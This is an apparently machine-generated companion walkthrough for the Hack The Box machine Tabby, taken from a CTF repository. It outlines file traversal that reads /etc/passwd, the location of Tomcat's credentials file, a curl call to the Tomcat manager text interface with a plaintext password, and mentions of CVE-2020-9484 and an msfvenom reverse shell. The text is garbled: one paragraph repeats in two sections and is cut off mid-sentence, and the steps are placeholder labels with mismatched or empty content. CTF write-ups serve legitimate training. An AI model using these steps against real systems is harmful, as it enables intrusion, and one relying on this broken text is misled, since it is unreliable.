# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2DE06B395A292E35`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Tabby/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Tabby/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon port scan 22/tcp ssh 80/tcp http 8080/tcp http web-content scan very sadly, we did not get anything useful and no existed sub-domain. In the main page only have a useful url http://megahosting.htb/news.php?file=statement And we successfully get the File traversal vulnerability And when we come to the port 8080, there is a tomcat service Then we can successfully login to admin dashboard. And we can find the version of tomcat Apache Tomcat/9.0.31 (Ubuntu) Important: Remote Code Execution via session persistence CVE-2020-9484 The user tomcat has admin-gui, but not manager-gui, which means I can’t access the manager webapp: The tomcat user did have another permission, manager-script. This is to allow access to the text-based web service located at /manager/text. There’s a list of commands here. We can use msfvenom to create the reverse shell payload and we just need to upload it and

## Concept

1, Recon port scan 22/tcp ssh 80/tcp http 8080/tcp http web-content scan very sadly, we did not get anything useful and no existed sub-domain. In the main page only have a useful url http://megahosting.htb/news.php?file=statement And we successfully get the File traversal vulnerability And when we come to the port 8080, there is a tomcat service Then we can successfully login to admin dashboard. And we can find the version of tomcat Apache Tomcat/9.0.31 (Ubuntu) Important: Remote Code Execution via session persistence CVE-2020-9484 The user tomcat has admin-gui, but not manager-gui, which means I can’t access the manager webapp: The tomcat user did have another permission, manager-script. This is to allow access to the text-based web service located at /manager/text. There’s a list of commands here. We can use msfvenom to create the reverse shell payload and we just need to upload it and

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
/etc/passwd
root:x:0:0:root:/root:/bin/bash
......
tomcat:x:997:997::/opt/tomcat:/bin/false
mysql:x:112:120:MySQL Server,,,:/nonexistent:/bin/false
ash:x:1000:1000:clive:/home/ash:/bin/bash
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** NOTE: For security reasons, using the manager webapp is restricted to users with role "manager-gui". The host-manager webapp is restricted to users with role "admin-gui". Users are defined in `/etc/tomcat9/tomcat-users.xml`.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
find / -name tomcat-users.xml

/usr/share/tomcat9/etc/tomcat-users.xml
/etc/tomcat9/tomcat-users.xml
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -u 'tomcat:$3cureP4s5w0rd123!' http://{target_ip}:8080/manager/text/list

OK - Listed applications for virtual host [localhost]
/:running:0:ROOT
/examples:running:0:/usr/share/tomcat9-examples/examples
/host-manager:running:1:/usr/share/tomcat9-admin/host-manager
/manager:running:0:/usr/share/tomcat9-admin/manager
/docs:running:0:/usr/share/tomcat9-docs/docs
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** uid=1000(ash) gid=1000(ash) groups=1000(ash),4(adm),24(cdrom),30(dip),46(plugdev),116(lxd)

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Tabby/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Tabby/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
